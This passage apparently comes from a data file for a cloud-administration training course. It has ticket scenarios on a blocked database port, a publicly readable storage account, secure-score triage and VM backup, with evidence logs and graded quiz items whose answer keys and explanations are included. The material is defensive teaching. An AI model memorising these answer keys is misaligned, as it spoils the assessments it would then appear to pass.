          "Subject: Shop app down since the deploy\n\nHi,\nThe web server vm-web01 (10.20.2.4) shows \"cannot connect to database\" on every page. The database server is 10.20.3.5 and listens on TCP 1433. I did not change any code. Our infrastructure pipeline ran yesterday afternoon. The app tier at 10.20.4.0/24 and the admins at 10.20.9.0/24 are not affected.\nCan you sort it? I would rather not just open everything up.",
      },
      {
        id: "test",
        title: "Test from vm-web01",
        kind: "log",
        body:
          "PS> Resolve-DnsName sql-shop.internal.example\nName                          Type  TTL  IPAddress\nsql-shop.internal.example     A     300  10.20.3.5\n\nPS> Test-NetConnection -ComputerName 10.20.3.5 -Port 1433\nWARNING: TCP connect to (10.20.3.5 : 1433) failed\nComputerName           : 10.20.3.5\nRemotePort             : 1433\nTcpTestSucceeded       : False\n\n(The attempt took about 21 seconds before failing.)",
      },
      {
        id: "activity",
        title: "Activity log, resource group rg-shop, last 2 days",
        kind: "table",
        body:
          "Time (UTC) | Who | What\nYesterday 14:02 | svc-infra-pipeline | Create or update network security rule (nsg-data / deny-sql-from-vnet)\nYesterday 14:02 | svc-infra-pipeline | Update network security group (nsg-data)\nYesterday 09:40 | Priya Nair | Update virtual machine (vm-app01)",
      },
      {
        id: "rules",
        title: "Effective inbound rules on the database network interface",
        kind: "table",
        body:
          "Priority | Name | Port | Source | Action\n100 | allow-admin-sql | 1433 | 10.20.9.0/24 | Allow\n110 | deny-sql-from-vnet | 1433 | VirtualNetwork | Deny\n200 | allow-app-sql | 1433 | 10.20.4.0/24 | Allow\n65000 | AllowVnetInBound | Any | VirtualNetwork | Allow\n65500 | DenyAllInBound | Any | Any | Deny",
      },
      {
        id: "routes",
        title: "Next hop from vm-web01 to 10.20.3.5",
        kind: "log",
        body:
          "$ az network watcher show-next-hop --resource-group rg-shop --vm vm-web01 --source-ip 10.20.2.4 --dest-ip 10.20.3.5\n\nNextHopType    NextHopIpAddress    RouteTableId\n-------------  ------------------  -------------\nVnetLocal      None                System Route",
      },
    ],
    parts: [
      {
        id: "symptom",
        kind: "single",
        lesson: 1,
        prompt: "Which of these is the best-defined symptom to write at the top of the ticket?",
        options: [
          { id: "a", label: "The database is down." },
          { id: "b", label: "vm-web01 (10.20.2.4) times out on TCP 1433 to 10.20.3.5 since yesterday's deployment." },
          { id: "c", label: "The network is slow and the app is broken." },
          { id: "d", label: "Jamal thinks the firewall changed." },
        ],
        answer: "b",
        explanation:
          "Lesson 1: a symptom names the source, the destination, the port and the time it started. \"The database is down\" is a guess about the cause, not a symptom you can test.",
      },
      {
        id: "failure",
        kind: "single",
        lesson: 1,
        prompt: "The name resolves to 10.20.3.5 and the connection test fails after about 21 seconds with no answer. What does that most likely mean?",
        options: [
          { id: "a", label: "Name resolution is wrong, so the DNS settings need fixing first." },
          { id: "b", label: "Packets arrived and nothing is listening on port 1433 (connection refused)." },
          { id: "c", label: "Something is silently dropping the packets: a security rule or a route." },
          { id: "d", label: "The database password was changed." },
        ],
        answer: "c",
        explanation:
          "Lesson 1: a timeout usually means a silent drop. DNS already returned the right private address, and a refusal would come back quickly. The next layers to check are the rules and the routes.",
      },
      {
        id: "method",
        kind: "order",
        lesson: 1,
        prompt: "Put the steps of the troubleshooting method in order.",
        items: [
          { id: "retest", label: "Retest from vm-web01, the original source" },
          { id: "symptom", label: "Define the symptom: source, destination, port and when it started" },
          { id: "note", label: "Write the note: root cause, fix and evidence" },
          { id: "changed", label: "Ask what changed (the activity log)" },
          { id: "fix", label: "Make one change, the narrowest that works" },
          { id: "path", label: "Work along the path with the diagnostic tools" },
        ],
        answer: ["symptom", "changed", "path", "fix", "retest", "note"],
        explanation:
          "Lessons 1 and 5: define the symptom, find what changed, then follow the path layer by layer. Change one thing, retest from the original source and only then write the note.",
      },
      {
        id: "tools",
        kind: "table",
        lesson: 2,
        prompt: "Match each tool to the question it answers.",
        columns: ["Tool", "Question it answers"],
        rows: [
          { id: "t1", label: "Effective security rules", cells: [{ id: "t1", column: "Question it answers" }] },
          { id: "t2", label: "Effective routes", cells: [{ id: "t2", column: "Question it answers" }] },
          { id: "t3", label: "Next hop", cells: [{ id: "t3", column: "Question it answers" }] },
          { id: "t4", label: "IP flow verify", cells: [{ id: "t4", column: "Question it answers" }] },
        ],
        options: [
          { id: "merged", label: "Which merged rules apply to this network interface, in priority order?" },
          { id: "table", label: "Which route table does this interface really use?" },
          { id: "where", label: "Where would a packet to this address be sent?" },
          { id: "which", label: "Which single rule allows or denies this one connection?" },
        ],
        answer: { t1: "merged", t2: "table", t3: "where", t4: "which" },
        explanation:
          "Lesson 2: effective rules and effective routes show the combined settings for one interface, next hop shows where a packet goes, and IP flow verify tests one 5-tuple against the effective rules and names the rule that decides it.",
      },
      {
        id: "routing",
        kind: "single",
        lesson: 2,
        prompt: "Read the next-hop result from vm-web01. What does it tell you?",
        options: [
          { id: "a", label: "Routing is fine: the next hop is the virtual network, so there is a route and the cause is elsewhere." },
          { id: "b", label: "Routing is the cause: a next hop of VnetLocal means the packets are blackholed." },
          { id: "c", label: "The route table needs a custom route through a firewall appliance." },
          { id: "d", label: "Peering is missing between the two subnets." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a next hop of None would mean a missing or blackholed route. VnetLocal with a system route means traffic to 10.20.3.5 is delivered inside the virtual network, which moves the search to the destination's inbound rules.",
      },
      {
        id: "blocker",
        kind: "single",
        lesson: 2,
        prompt: "Using the effective inbound rules, which rule drops the web server's connection?",
        options: [
          { id: "a", label: "allow-admin-sql (priority 100)" },
          { id: "b", label: "deny-sql-from-vnet (priority 110)" },
          { id: "c", label: "allow-app-sql (priority 200)" },
          { id: "d", label: "DenyAllInBound (priority 65500)" },
        ],
        answer: "b",
        explanation:
          "Lesson 2: the lowest priority number is checked first and the first match decides. The web server (10.20.2.4) is not in 10.20.9.0/24, so rule 100 does not match, and rule 110 denies it before the allow at 200 or the default allow at 65000 can apply. The activity log shows the pipeline created that deny yesterday.",
      },
      {
        id: "fix",
        kind: "single",
        lesson: 5,
        prompt: "Which change is the narrowest fix that works?",
        options: [
          { id: "a", label: "Allow TCP 1433 from Any to Any at priority 100." },
          { id: "b", label: "Allow TCP 1433 from 10.20.2.0/24 to 10.20.3.0/24 at priority 105, above the deny." },
          { id: "c", label: "Allow TCP 1433 from 10.20.2.0/24 to 10.20.3.0/24 at priority 300." },
          { id: "d", label: "Delete the whole network security group." },
        ],
        answer: "b",
        explanation:
          "Lesson 5: allow one port from the web subnet to the database subnet only. The rule must have a lower number than the deny at 110 or it never matches, which is why priority 300 fails. \"Any\" opens the database to everyone, and deleting the NSG removes every other protection.",
      },
      {
        id: "verify",
        kind: "single",
        lesson: 3,
        prompt: "How should you confirm the fix?",
        options: [
          { id: "a", label: "Run the connection test from your own laptop and, if it succeeds, close the ticket." },
          { id: "b", label: "Run connection troubleshoot (or Test-NetConnection) from vm-web01 to 10.20.3.5 on port 1433." },
          { id: "c", label: "Start a packet capture and leave it running for a week." },
          { id: "d", label: "Check that the new rule appears in the portal." },
        ],
        answer: "b",
        explanation:
          "Lessons 3 and 5: retest from the original source. A test from a different subnet proves nothing about the failing path, and seeing the rule in the portal does not show that traffic now passes.",
      },
      {
        id: "flowlogs",
        kind: "multi",
        lesson: 4,
        prompt: "Which statements about flow logs are true? Choose all that apply.",
        options: [
          { id: "records", label: "They record connection summaries and whether each was allowed or denied." },
          { id: "content", label: "They record the content of the data sent." },
          { id: "history", label: "They must be enabled before the problem occurs for the history to exist." },
          { id: "delay", label: "They are not instant: entries arrive after a delay of minutes." },
          { id: "forever", label: "They should be kept forever, whatever the storage cost." },
        ],
        answer: ["records", "history", "delay"],
        explanation:
          "Lesson 4: flow logs hold who talked to whom and the verdict, not the content. They help only if enabled earlier, they lag, and retention should match your policy rather than run forever.",
      },
      {
        id: "note",
        kind: "multi",
        lesson: 5,
        prompt: "Which items belong in the root-cause note? Choose all that apply.",
        options: [
          { id: "cause", label: "The cause: deny-sql-from-vnet (priority 110) was added by the pipeline yesterday and blocks the web subnet." },
          { id: "fixed", label: "The fix: the narrow allow from 10.20.2.0/24 on TCP 1433, and the retest result." },
          { id: "template", label: "A change to the infrastructure template so the next deployment keeps the fix." },
          { id: "blame", label: "A statement that the developers broke it by deploying." },
          { id: "any", label: "A reminder to allow Any source if it happens again." },
        ],
        answer: ["cause", "fixed", "template"],
        explanation:
          "Lesson 5: record the root cause, the fix and the evidence of the retest, and fix the template. Otherwise drift returns and the next pipeline run resets the rule. Blame and \"allow Any\" do not help the next person.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "storage-security-and-encryption",
    slug: "fix-a-publicly-readable-bucket",
    ticket: {
      id: "INC-3037",
      title: "Fix a Publicly Readable Bucket",
      priority: "Critical",
      from: "Nina Haas, Security Analyst",
      request:
        "A researcher says they can read our customer files without logging in. Please close it now, find out what was exposed and whether anyone outside took it, and stop it happening again.",
      requirements: [
        "Remove public access immediately",
        "Find what was exposed",
        "Check access logs",
        "Block public access at account level",
      ],
    },
    evidence: [
      {
        id: "report",
        title: "The researcher's report",
        kind: "email",
        body:
          "Subject: Customer files readable without sign-in\n\nHello,\nWhile testing I opened https://stshopdata.blob.core.windows.net/invoices/2026/inv-0412.pdf in a private browser window with no login and it downloaded. The same worked for the exports container. I have not shared anything. I would like to hear back.\nRegards, an independent researcher",
      },
      {
        id: "containers",
        title: "Containers in stshopdata",
        kind: "log",
        body:
          "$ az storage account show --name stshopdata --resource-group rg-shop --query allowBlobPublicAccess\ntrue\n\n$ az storage container list --account-name stshopdata --auth-mode login --query \"[].{name:name, access:properties.publicAccess}\" --output table\n\nName       Access\n---------  ---------\ninvoices   blob\nexports    container\nreports    None\nlogos      blob",
      },
      {
        id: "contents",
        title: "What each container holds",
        kind: "table",
        body:
          "Container | Contents\ninvoices | Customer invoices (names, addresses)\nexports | Weekly customer exports (contact details)\nreports | Internal sales reports\nlogos | Public company logos for the website",
      },
      {
        id: "logs",
        title: "Storage blob log, last 24 hours (excerpt)",
        kind: "table",
        body:
          "Time (UTC) | Operation | Authorization | Caller IP | Object\n08:14 | GetBlob | OAuth | 203.0.113.20 | invoices/2026/inv-0398.pdf\n09:51 | GetBlob | Anonymous | 198.51.100.77 | invoices/2026/inv-0412.pdf\n09:52 | ListBlobs | Anonymous | 198.51.100.77 | exports\n09:53 | GetBlob | Anonymous | 198.51.100.77 | exports/customers-wk50.csv\n11:30 | GetBlob | Anonymous | 192.0.2.41 | logos/logo.png\n13:05 | GetBlob | SharedKey | 203.0.113.8 | invoices/2026/inv-0405.pdf",
      },
    ],
    parts: [
      {
        id: "exposed",
        kind: "table",
        lesson: 5,
        prompt: "Read the container list. Mark whether each container allows anonymous reads while the account setting stays on.",
        columns: ["Container", "Anonymous reads"],
        rows: [
          { id: "invoices", label: "invoices", cells: [{ id: "invoices", column: "Anonymous reads" }] },
          { id: "exports", label: "exports", cells: [{ id: "exports", column: "Anonymous reads" }] },
          { id: "reports", label: "reports", cells: [{ id: "reports", column: "Anonymous reads" }] },
          { id: "logos", label: "logos", cells: [{ id: "logos", column: "Anonymous reads" }] },
        ],
        options: [
          { id: "blob", label: "Blobs readable if the URL is known" },
          { id: "list", label: "Blobs readable and the container can be listed" },
          { id: "none", label: "Not readable anonymously" },
          { id: "write", label: "Readable and writable by anyone" },
        ],
        answer: { invoices: "blob", exports: "list", reports: "none", logos: "blob" },
        explanation:
          "Lesson 5: the public access level of each container is private (None), blob or container. Anonymous reads work only when both the account setting and the container permit them. Here the account allows it, so invoices and logos give blobs to anyone with the URL, and exports also lets anyone list it.",
      },
      {
        id: "first",
        kind: "single",
        lesson: 5,
        prompt: "Which single action closes every container at once?",
        options: [
          { id: "a", label: "Set each container to private, one by one, and hope none is missed" },
          { id: "b", label: "Turn off allow blob anonymous access on the storage account" },
          { id: "c", label: "Rotate the account keys" },
          { id: "d", label: "Turn on customer-managed keys" },
        ],
        answer: "b",
        explanation:
          "Lesson 5: switching the account setting off overrides every container, so it is both the fastest fix and the best guardrail. Keys do not matter for anonymous reads, and encryption protects stored media, not a request the service is willing to answer.",
      },
      {
        id: "logos",
        kind: "single",
        lesson: 5,
        prompt: "The website loads logos/logo.png anonymously. What should you do about that when you close the account?",
        options: [
          { id: "a", label: "Nothing: anonymous access can stay on for the whole account just for the logos" },
          { id: "b", label: "Move the public logos to a separate account, or serve them through a front end such as a CDN, and keep this account private" },
          { id: "c", label: "Move the invoices into the logos container" },
          { id: "d", label: "Leave the setting on and rely on the file names being hard to guess" },
        ],
        answer: "b",
        explanation:
          "Lessons 2 and 5: separate accounts for separate security needs are easier to secure. Customer data and public images should not share an account whose guardrail has to stay open.",
      },
      {
        id: "outside",
        kind: "multi",
        lesson: 5,
        prompt: "Read the blob log. Which requests were made by someone outside without signing in? Choose all that apply.",
        options: [
          { id: "r1", label: "09:51 GetBlob invoices/2026/inv-0412.pdf from 198.51.100.77" },
          { id: "r2", label: "09:52 ListBlobs exports from 198.51.100.77" },
          { id: "r3", label: "09:53 GetBlob exports/customers-wk50.csv from 198.51.100.77" },
          { id: "r4", label: "08:14 GetBlob invoices/2026/inv-0398.pdf from 203.0.113.20" },
          { id: "r5", label: "13:05 GetBlob invoices/2026/inv-0405.pdf from 203.0.113.8" },
        ],
        answer: ["r1", "r2", "r3"],
        explanation:
          "Lesson 5: the Authorization column shows how each request was authorised. Anonymous means no credentials, so the three requests from 198.51.100.77 read an invoice, listed the exports container and downloaded a customer file. The OAuth and SharedKey requests were signed in. (The logo request at 11:30 was anonymous too, but logos are public by design.)",
      },
      {
        id: "authtypes",
        kind: "table",
        lesson: 6,
        prompt: "Match each Authorization value in the log to what it means.",
        columns: ["Authorization value", "Meaning"],
        rows: [
          { id: "oauth", label: "OAuth", cells: [{ id: "oauth", column: "Meaning" }] },
          { id: "sharedkey", label: "SharedKey", cells: [{ id: "sharedkey", column: "Meaning" }] },
          { id: "anon", label: "Anonymous", cells: [{ id: "anon", column: "Meaning" }] },
        ],
        options: [
          { id: "entra", label: "Signed in with Entra ID, so the log can name the identity" },
          { id: "key", label: "Signed with an account key: full control and no way to tell who used it" },
          { id: "none", label: "No credentials at all" },
        ],
        answer: { oauth: "entra", sharedkey: "key", anon: "none" },
        explanation:
          "Lesson 6: storage logs record how each request was authorised. Shared Key requests are the weak spot, since the account key cannot say who used it, which is why identity-based access is preferred.",
      },
      {
        id: "exposure",
        kind: "single",
        lesson: 5,
        prompt: "What do the logs tell you about the exposure?",
        options: [
          { id: "a", label: "Nothing was taken, because nobody signed in" },
          { id: "b", label: "At least one outside address read an invoice and a customer export, so this is a data exposure incident to report to the security team and the data owner" },
          { id: "c", label: "Only the logos were requested anonymously" },
          { id: "d", label: "The logs cannot help, because storage never records requests" },
        ],
        answer: "b",
        explanation:
          "Lesson 5: check the logs for who requested what and from where. Here customer data was downloaded by an outside address. Without logging turned on beforehand you could not tell, so confirm logging stays enabled.",
      },
      {
        id: "guardrails",
        kind: "multi",
        lesson: 5,
        prompt: "Which measures stop this happening again? Choose all that apply.",
        options: [
          { id: "setting", label: "Keep allow blob anonymous access off at the account level" },
          { id: "policy", label: "An Azure Policy that denies or audits storage accounts that allow public access" },
          { id: "defender", label: "Use Defender for Cloud to report exposed storage" },
          { id: "cmk", label: "Switch to customer-managed keys, because that blocks anonymous reads" },
          { id: "tls", label: "Set the minimum TLS version higher, because that makes the container private" },
        ],
        answer: ["setting", "policy", "defender"],
        explanation:
          "Lesson 5: fix the cause with a guardrail that prevents the mistake, and monitoring that reports it. Keys and TLS settings protect other things, but neither stops a service that is allowed to answer anonymous requests.",
      },
      {
        id: "partner",
        kind: "single",
        lesson: 3,
        prompt: "A partner still needs to download one invoice. What is the safest way to share it?",
        options: [
          { id: "a", label: "Send the account key" },
          { id: "b", label: "Turn the invoices container public again for a day" },
          { id: "c", label: "Create a read-only user delegation SAS for that one blob that expires in an hour" },
          { id: "d", label: "Create an account SAS with full permissions valid for a year" },
        ],
        answer: "c",
        explanation:
          "Lesson 3: a SAS grants limited, time-bound access. Use the least permission and the shortest life, and prefer the user delegation type that is signed with Entra credentials rather than the account key. A SAS is a bearer token, so send it over a safe channel.",
      },
      {
        id: "afterwards",
        kind: "multi",
        lesson: 5,
        prompt: "After closing the access, which follow-up steps are needed? Choose all that apply.",
        options: [
          { id: "confirm", label: "Confirm from outside that an anonymous request now fails and record the time" },
          { id: "report", label: "Write an incident report with the timeline and tell the security team and the data owner" },
          { id: "rotate", label: "Rotate any account keys or SAS tokens that may have leaked" },
          { id: "close", label: "Close the ticket because the container is private now" },
          { id: "delete", label: "Delete the logs so the exposure cannot be seen again" },
        ],
        answer: ["confirm", "report", "rotate"],
        explanation:
          "Lesson 5: closing access is not the end. Prove it from outside, rotate anything that may have leaked, and write the report. The logs are the evidence and must be kept.",
      },
      {
        id: "keys",
        kind: "single",
        lesson: 6,
        prompt: "The SharedKey request at 13:05 came from the office. What is the long-term improvement?",
        options: [
          { id: "a", label: "Give everyone the Owner role so keys are not needed" },
          { id: "b", label: "Move users and applications to Entra ID with data roles such as Storage Blob Data Reader, then turn off shared key access" },
          { id: "c", label: "Post the account key in the team chat so it is easy to find" },
          { id: "d", label: "Do nothing: shared keys are the safest option" },
        ],
        answer: "b",
        explanation:
          "Lesson 6: an account key gives full control and cannot name the user. Check the logs for what still depends on keys, move those to Entra ID data roles (management roles such as Owner do not grant blob data access), and then turn off shared key access.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "cloud-security-posture-management",
    slug: "raise-the-secure-score",
    ticket: {
      id: "REQ-3051",
      title: "Raise the Secure Score",
      priority: "Normal",
      from: "Nina Haas, Security Analyst",
      request:
        "Our security score is 38%. Which fixes help most, and can you do the quick ones? Triage the recommendations below, pick the five that matter most, and tell me what to write in the closing note.",
      requirements: [
        "Use the evidence on this page: Nina's note, the open recommendations, the attack path and the baseline files.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Nina's note",
        kind: "email",
        body:
          "Subject: Secure score 38%\n\nHi,\nThe review came back with a low secure score and a long list. I do not have time to fix everything this week. Please rank the findings by risk and effort, do the five that matter most, and send me a short note I can forward to Dr Okafor. Production is the subscription sub-prod; the test subscription is sub-test.\nThanks, Nina",
      },
      {
        id: "recs",
        title: "Open recommendations",
        kind: "table",
        body:
          "Recommendation | Severity | Resource | Exposure | Effort to fix\nStorage account allows public blob access | High | stcustexports01 (customer exports, sub-prod) | Internet | Low\nManagement port 3389 open to the internet | High | vm-web01 (sub-prod) | Internet | Medium\nMFA not enforced for admin accounts | High | 4 admin users | Identity | Medium\nDiagnostic logs not enabled | Medium | kv-app-prod (sub-prod) | Internal | Low\nResources missing a cost-centre tag | Low | 41 resources | Internal | Low\nPublic blob access allowed | High | sttestscratch02 (empty test data, sub-test) | Internet | Low",
      },
      {
        id: "path",
        title: "Attack path (Defender CSPM)",
        kind: "note",
        body:
          "Attack path, risk level: Critical\n1. vm-web01 is exposed to the internet (RDP 3389 open to 0.0.0.0/0)\n2. vm-web01 has a known high-severity vulnerability\n3. vm-web01 uses a managed identity with the Contributor role on rg-prod\n4. Target: kv-app-prod, which holds production database passwords",
      },
      {
        id: "baseline",
        title: "Baseline saved before any change",
        kind: "log",
        body:
          "$ az security secure-scores list --output json > secure-score-baseline.json\n$ az security assessment list --query \"[?status.code=='Unhealthy'].displayName\" --output tsv | sort | uniq -c | sort -rn > open-findings-before.txt\n\nSecure score: 38%\nHigh findings: 14\nOpen assessments: 62",
      },
    ],
    parts: [
      {
        id: "meaning",
        kind: "single",
        lesson: 1,
        prompt: "Dr Okafor asks whether the posture tool is the same thing as the threat detection plans. What is the right answer?",
        options: [
          { id: "a", label: "No. Posture management finds unsafe settings (is the door unlocked?). Threat detection watches for someone using them (is someone walking through?). We need both, and neither fixes anything by itself." },
          { id: "b", label: "Yes. Turning on Defender for Cloud means attacks are detected and blocked automatically." },
          { id: "c", label: "No. Posture tools fix the misconfigurations they find without any person acting." },
          { id: "d", label: "Yes. A good secure score means nobody is attacking us." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: posture tools discover, assess and recommend; people (or automation) still fix. Posture asks whether the door is unlocked, threat detection asks whether someone is walking through it.",
      },
      {
        id: "score",
        kind: "multi",
        lesson: 2,
        prompt: "Nina asks how to read the score. Which statements are true? Choose all that apply.",
        options: [
          { id: "pct", label: "Secure score is the points earned divided by the points available, shown as a percentage." },
          { id: "prop", label: "A control earns points in proportion to its healthy resources, so fixing the last unhealthy resources is what finishes it." },
          { id: "delay", label: "The score updates on a schedule, so a fix does not show up straight away." },
          { id: "instant", label: "The score changes the moment a fix is applied." },
          { id: "count", label: "The number of unhealthy resources is always the number of separate problems." },
        ],
        answer: ["pct", "prop", "delay"],
        explanation:
          "Lesson 2: the score is a percentage of points, controls earn points in proportion to healthy resources, and scores wait for the next assessment. One bad template can make hundreds of resources unhealthy, so the count is not the number of problems.",
      },
      {
        id: "rank",
        kind: "table",
        lesson: 3,
        prompt: "Rank the five production recommendations. Give each a fix order from the options (1 is first). Use risk, exposure and effort from the table.",
        columns: ["Recommendation", "Fix order"],
        rows: [
          { id: "blob", label: "Public blob access on stcustexports01 (customer exports, internet, low effort)", cells: [{ id: "blob", column: "Fix order" }] },
          { id: "rdp", label: "Port 3389 open to the internet on vm-web01 (on the critical attack path)", cells: [{ id: "rdp", column: "Fix order" }] },
          { id: "mfa", label: "MFA not enforced for the four admin accounts", cells: [{ id: "mfa", column: "Fix order" }] },
          { id: "diag", label: "Diagnostic logs not enabled on kv-app-prod", cells: [{ id: "diag", column: "Fix order" }] },
          { id: "tags", label: "41 resources missing a cost-centre tag", cells: [{ id: "tags", column: "Fix order" }] },
        ],
        options: [
          { id: "o1", label: "1" },
          { id: "o2", label: "2" },
          { id: "o3", label: "3" },
          { id: "o4", label: "4" },
          { id: "o5", label: "5" },
        ],
        answer: { blob: "o1", rdp: "o2", mfa: "o3", diag: "o4", tags: "o5" },
        explanation:
          "Lesson 3: rank by risk and effort, and raise risk for internet-facing resources that hold sensitive data. The public customer exports are a high, internet-facing, low-effort quick win, then the exposed management port, then admin MFA, then logging, with a low-severity tag last. This is the same ranking as the table in the lesson.",
      },
      {
        id: "testacct",
        kind: "single",
        lesson: 3,
        prompt: "The recommendations also list public blob access on sttestscratch02, an empty test account in sub-test. Where does it belong in the ranking?",
        options: [
          { id: "a", label: "Below the production items: it is the same finding, but it holds nothing and is not production. Fix it afterwards, or hand it to its owner." },
          { id: "b", label: "First, because it has the same severity label as the production account." },
          { id: "c", label: "Never: ignore all test subscriptions." },
          { id: "d", label: "Exempt it so the score goes up." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a public storage account holding customer exports beats a public test account holding nothing. Severity alone is not the ranking, and exempting an item just to lift the score is a mistake from lesson 2.",
      },
      {
        id: "path",
        kind: "single",
        lesson: 6,
        prompt: "The attack path runs from vm-web01 (RDP open to the internet) through a vulnerability and a Contributor managed identity to the key vault holding database passwords. Which single fix removes the most risk quickly?",
        options: [
          { id: "a", label: "Close RDP to the internet (for example remove the allow-rdp-any rule and use Bastion or just-in-time access). Breaking one link breaks the path." },
          { id: "b", label: "Suppress the attack path so it disappears from the list." },
          { id: "c", label: "Add the cost-centre tags, because they are the quickest." },
          { id: "d", label: "Do nothing until the secure score reaches 100%." },
        ],
        answer: "a",
        explanation:
          "Lesson 6: fixing one recommendation on a path can break it, and closing the open management port is a link in this path. Suppressing paths hides them without fixing anything. Lesson 4 gives Bastion and just-in-time access as the way to keep admin access without exposing RDP. Attack paths need the paid Defender CSPM plan, so check the plan before promising them in a report.",
      },
      {
        id: "fix",
        kind: "table",
        lesson: 4,
        prompt: "Match each fix to the finding it solves.",
        columns: ["Finding", "Fix"],
        rows: [
          { id: "blob", label: "Public blob access on stcustexports01", cells: [{ id: "blob", column: "Fix" }] },
          { id: "rdp", label: "RDP open to the internet on vm-web01", cells: [{ id: "rdp", column: "Fix" }] },
          { id: "mfa", label: "MFA not enforced for the admin accounts", cells: [{ id: "mfa", column: "Fix" }] },
          { id: "diag", label: "Diagnostic logs not enabled on kv-app-prod", cells: [{ id: "diag", column: "Fix" }] },
        ],
        options: [
          { id: "storage", label: "az storage account update --allow-blob-public-access false (with HTTPS only and TLS 1.2)" },
          { id: "nsg", label: "Delete the NSG rule that allows RDP from any source, and use Bastion or just-in-time access" },
          { id: "ca", label: "Require MFA for administrators with Conditional Access or security defaults" },
          { id: "law", label: "Send diagnostic logs to a Log Analytics workspace" },
          { id: "purge", label: "Turn on purge protection on every Key Vault" },
        ],
        answer: { blob: "storage", rdp: "nsg", mfa: "ca", diag: "law" },
        explanation:
          "Lesson 4: public storage is fixed by blocking anonymous access, open management ports by removing the rule and using Bastion or just-in-time access, weak identity by requiring MFA for administrators, and missing logging by sending diagnostic logs to Log Analytics. Purge protection is a real Key Vault fix, but it does not match any of these four findings (and cannot be turned off afterwards).",
      },
      {
        id: "note",
        kind: "multi",
        lesson: 5,
        prompt: "Nina wants a closing note she can forward. Which items belong in it? Choose all that apply.",
        options: [
          { id: "base", label: "The baseline and the new score (38% before, the new figure after the next assessment) and the High findings before and after." },
          { id: "fixed", label: "What was fixed and what risk that removed, for example the public customer exports and the open RDP port." },
          { id: "remain", label: "What remains, and which items need an owner decision." },
          { id: "next", label: "A date for the next review." },
          { id: "promise", label: "A promise of 100% by Friday." },
          { id: "suppress", label: "The remaining findings suppressed with no reason, so the number looks better." },
        ],
        answer: ["base", "fixed", "remain", "next"],
        explanation:
          "Lesson 5: record a baseline, say in plain language what was found, fixed and what remains, and set the next review. Some recommendations do not apply or are accepted risks, so 100% is not a goal, and suppressing without a reason or review date is a mistake.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "cloud-backup-and-restore-services",
    slug: "set-up-vm-backup-and-test-a-restore",
    ticket: {
      id: "REQ-3040",
      title: "Set Up VM Backup and Test a Restore",
      priority: "High",
      from: "Hannah Brooks, Operations Director",
      request:
        "Last week someone deleted the finance folder on a file server and we had nothing to bring it back from. If a file is deleted or a server fails, can we get it back? Please set up daily backups, keep them for a month, store them away from the servers and prove a restore works. I need to know how much data we could lose and how long we would be down.",
      requirements: [
        "Daily backup, 30 days kept",
        "Backups stored separately from the VM",
        "Test a restore",
        "Document RPO and RTO",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Hannah's note",
        kind: "email",
        body:
          "Subject: Backups\n\nHi,\nThe finance folder on vm-files01 was deleted on Tuesday and we lost two days of work. Finance can live with losing a day of work at most and wants to be back within four hours of a failure. Our servers are in UK South. The cloud team says the disks are replicated to other zones, so we should be fine, but I would like it in writing that we can recover.\nThanks, Hannah",
      },
      {
        id: "inventory",
        title: "Server inventory",
        kind: "table",
        body:
          "VM | Purpose | Data disk | Backup\nvm-files01 | Finance file server | 512 GiB | none\nvm-app01 | Internal web app | 128 GiB | none\nvm-web02 | Public website (rebuilt from Git) | none | none",
      },
      {
        id: "vaults",
        title: "Backup items already protected",
        kind: "log",
        body:
          "$ az backup item list --resource-group rg-prod --vault-name rsv-prod --output table\n\n(no items returned)\n\n$ az backup vault show --resource-group rg-prod --name rsv-prod --query location\n\"uksouth\"",
      },
    ],
    parts: [
      {
        id: "replication",
        kind: "single",
        lesson: 1,
        prompt: "The cloud team says zone-redundant disks mean the finance folder is already safe. What is the right answer?",
        options: [
          { id: "a", label: "No. Redundancy copies every change, including a deletion, so it keeps the service running but does not let you go back in time. A separate backup does." },
          { id: "b", label: "Yes. Every write is stored three times, so a deleted file can be recovered from another copy." },
          { id: "c", label: "Yes, but only after you turn on locally redundant storage." },
          { id: "d", label: "No. Zone redundancy only works for databases." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: redundancy protects against hardware failure, but a deletion or ransomware is replicated to every copy. A backup is a separate point-in-time copy, and for VMs the provider does not make one unless you ask.",
      },
      {
        id: "inventory",
        kind: "multi",
        lesson: 1,
        prompt: "Which VMs need a backup? Choose all that apply.",
        options: [
          { id: "files", label: "vm-files01, the finance file server" },
          { id: "app", label: "vm-app01, the internal web app with its own data disk" },
          { id: "web", label: "vm-web02, a stateless server rebuilt from Git" },
        ],
        answer: ["files", "app"],
        explanation:
          "Lesson 1: back up what holds data you cannot recreate. vm-web02 has no data disk and its configuration lives in source control, so rebuilding it is the recovery plan.",
      },
      {
        id: "numbers",
        kind: "table",
        lesson: 1,
        prompt: "Match Hannah's requirements to the two numbers that drive the design.",
        columns: ["Requirement", "Measure"],
        rows: [
          { id: "lose", label: "Lose at most one day of work", cells: [{ id: "lose", column: "Measure" }] },
          { id: "back", label: "Be back within four hours of a failure", cells: [{ id: "back", column: "Measure" }] },
        ],
        options: [
          { id: "rpo", label: "RPO (recovery point objective)" },
          { id: "rto", label: "RTO (recovery time objective)" },
          { id: "ret", label: "Retention" },
        ],
        answer: { lose: "rpo", back: "rto" },
        explanation:
          "Lesson 1: RPO is how much data you can afford to lose, measured in time, so one backup a day meets a one-day RPO at best. RTO is how long you can be down. Retention is how long recovery points are kept, which is a different question.",
      },
      {
        id: "vault",
        kind: "single",
        lesson: 2,
        prompt: "Where and how should the vault be set up for these servers?",
        options: [
          { id: "a", label: "A Recovery Services vault in UK South, the same region as the VMs, with its storage redundancy chosen before anything is protected." },
          { id: "b", label: "A vault in any region, because the VM can use a vault anywhere." },
          { id: "c", label: "Store the backups on a data disk of the VM itself so restores are fast." },
          { id: "d", label: "Create the vault after protecting the VMs, then pick its redundancy." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: create the vault in the same region as the resources it protects, and set storage redundancy first because it is locked once items are protected. Backups on the VM's own disk would be lost with the VM, which breaks 'stored separately'.",
      },
      {
        id: "policy",
        kind: "single",
        lesson: 2,
